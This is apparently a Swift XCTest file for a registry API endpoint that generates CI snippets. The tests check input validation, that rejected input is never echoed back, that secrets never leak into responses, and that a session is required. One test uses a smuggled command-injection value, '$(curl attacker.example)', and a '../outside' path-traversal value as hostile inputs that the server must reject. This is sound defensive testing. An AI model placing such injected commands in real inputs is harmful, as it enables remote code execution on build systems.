import RegistryCore
import XCTest
import XCTVapor
@testable import RegistryAPI

final class SnippetRouteTests: XCTestCase {
    private static let path = "api/integrations/snippets"

    private func withApp(authenticated: Bool = true, _ body: (Application) async throws -> Void) async throws {
        let app = try await Application.make(.testing)
        RegistryRouting.installProblemRenderer(app)
        app.tokenHasher = MirrorRouteTests.testHasher()
        app.sessionStoreFactory = { _ in MirrorRouteTests.StubSession(actor: authenticated ? MirrorRouteTests.actor() : nil) }
        do {
            try app.register(collection: SnippetController())
            try await body(app)
        } catch { try? await app.asyncShutdown(); throw error }
        try await app.asyncShutdown()
    }

    private static func session(_ req: inout XCTHTTPRequest) {
        req.headers.cookie = ["swr_session": .init(string: "s")]
        req.addCSRF(hasher: MirrorRouteTests.testHasher())
    }

    private func post(_ app: Application, _ json: String, contentType: HTTPMediaType = .json,
                      _ check: @escaping @Sendable (XCTHTTPResponse) async throws -> Void) async throws {
        try await app.test(.POST, Self.path, beforeRequest: { req in
            Self.session(&req)
            req.headers.contentType = contentType
            req.body = ByteBuffer(string: json)
        }, afterResponse: check)
    }

    /// 응답은 Core 의 출력과 같다(API 는 변환만 한다).
    func testEveryPlatformMatchesCore() async throws {
        try await withApp { app in
            for platform in CIPlatform.allCases {
                // Xcode Cloud 는 서명 주체 검사를 강제할 수 없어 그 입력을 거부한다(아래 테스트).
                let strict = platform != .xcodeCloud
                let json = #"{"platform":"\#(platform.rawValue)","authMode":"registryToken","registryURL":"https://registry.example.com","scope":"acme","packagePath":"server","signing":{"verificationEnabled":\#(strict)}}"#
                let expected = try CISnippetGenerator.generate(CISnippetInput(
                    platform: platform, authMode: .registryToken, registryURL: "https://registry.example.com",
                    scope: "acme", packagePath: "server", signing: CISigningOptions(verificationEnabled: strict)))
                try await self.post(app, json) { res async throws in
                    XCTAssertEqual(res.status, .ok)
                    XCTAssertEqual(res.headers.first(name: .cacheControl), "private, no-store")
                    let decoded = try res.content.decode(SnippetController.SnippetResponse.self)
                    XCTAssertEqual(decoded.snippets.map(\.fileName), expected.map(\.fileName))
                    XCTAssertEqual(decoded.snippets.map(\.format), expected.map(\.format.rawValue))
                    XCTAssertEqual(decoded.snippets.map(\.body), expected.map(\.body))
                    XCTAssertEqual(decoded.snippets.map { $0.caveats.map(\.code) }, expected.map { $0.caveats.map(\.code) })
                    XCTAssertEqual(decoded.snippets.map { $0.caveats.map(\.message) }, expected.map { $0.caveats.map(\.message) })
                }
            }
        }
    }

    func testInvalidInputIsRejectedWithoutEcho() async throws {
        try await withApp { app in
            let injected = "$(curl attacker.example)"
            for json in [
                #"{"platform":"gitHubActions","authMode":"registryToken","registryURL":"http://insecure.example.com"}"#,
                #"{"platform":"gitHubActions","authMode":"registryToken","registryURL":"https://registry.example.com","scope":"\#(injected)"}"#,
                #"{"platform":"gitHubActions","authMode":"registryToken","registryURL":"https://registry.example.com","packagePath":"../outside"}"#,
                #"{"platform":"gitHubActions","authMode":"registryToken","registryURL":"https://registry.example.com","signing":{"certificatePath":"cert.der"}}"#,
                #"{"platform":"xcodeCloud","authMode":"registryToken","registryURL":"https://registry.example.com","signing":{"verificationEnabled":true}}"#,
                #"{"platform":"xcodeCloud","authMode":"registryToken","registryURL":"https://registry.example.com","xcodeProjectPath":"/abs"}"#,
            ] {
                try await self.post(app, json) { res async in
                    XCTAssertEqual(res.status, .unprocessableEntity, json)
                    // 어느 입력이 틀렸는지는 `type` 의 식별자로 알린다(화면이 로케일별 문구를 고른다).
                    let type = (try? JSONDecoder().decode(RegistryProblem.self, from: Data(res.body.string.utf8)))?.type ?? ""
                    XCTAssertTrue(type.hasPrefix(SnippetController.problemTypePrefix), json)
                    XCTAssertNotNil(CISnippetError.Field(rawValue: String(type.dropFirst(SnippetController.problemTypePrefix.count))), json)
                    XCTAssertFalse(res.body.string.contains("attacker.example"))
                }
            }
            // 모르는 플랫폼·누락된 필드·JSON 이 아닌 본문은 디코드 단계에서 400 이다.
            for json in [#"{"platform":"travis","authMode":"registryToken","registryURL":"https://registry.example.com"}"#,
                         #"{"platform":"gitHubActions"}"#, "not json"] {
                try await self.post(app, json) { res async in XCTAssertEqual(res.status, .badRequest, json) }
            }
            try await self.post(app, "{}", contentType: .plainText) { res async in XCTAssertEqual(res.status, .unsupportedMediaType) }
            try await self.post(app, String(repeating: " ", count: SnippetController.maxBodyBytes + 1)) { res async in
                XCTAssertEqual(res.status, .payloadTooLarge)
            }
        }
    }

    /// 입력에 시크릿을 받을 자리가 없으므로, 모르는 필드로 보낸 값은 응답 어디에도 나타나지 않는다.
    func testSecretLookingFieldsNeverAppearInTheResponse() async throws {
        try await withApp { app in
            let json = #"{"platform":"gitLabCI","authMode":"netrcData","registryURL":"https://registry.example.com","token":"sk-live-SECRET","netrcData":"machine x login token password SECRET-VALUE"}"#
            try await self.post(app, json) { res async in
                XCTAssertEqual(res.status, .ok)
                XCTAssertFalse(res.body.string.contains("SECRET"))
                XCTAssertTrue(res.body.string.contains("SWIFTPM_NETRC_DATA"))
            }
        }
    }

    func testRequiresSession() async throws {
        try await withApp(authenticated: false) { app in
            try await self.post(app, #"{"platform":"gitHubActions","authMode":"registryToken","registryURL":"https://registry.example.com"}"#) { res async in
                XCTAssertEqual(res.status, .unauthorized)
            }
        }
    }
}
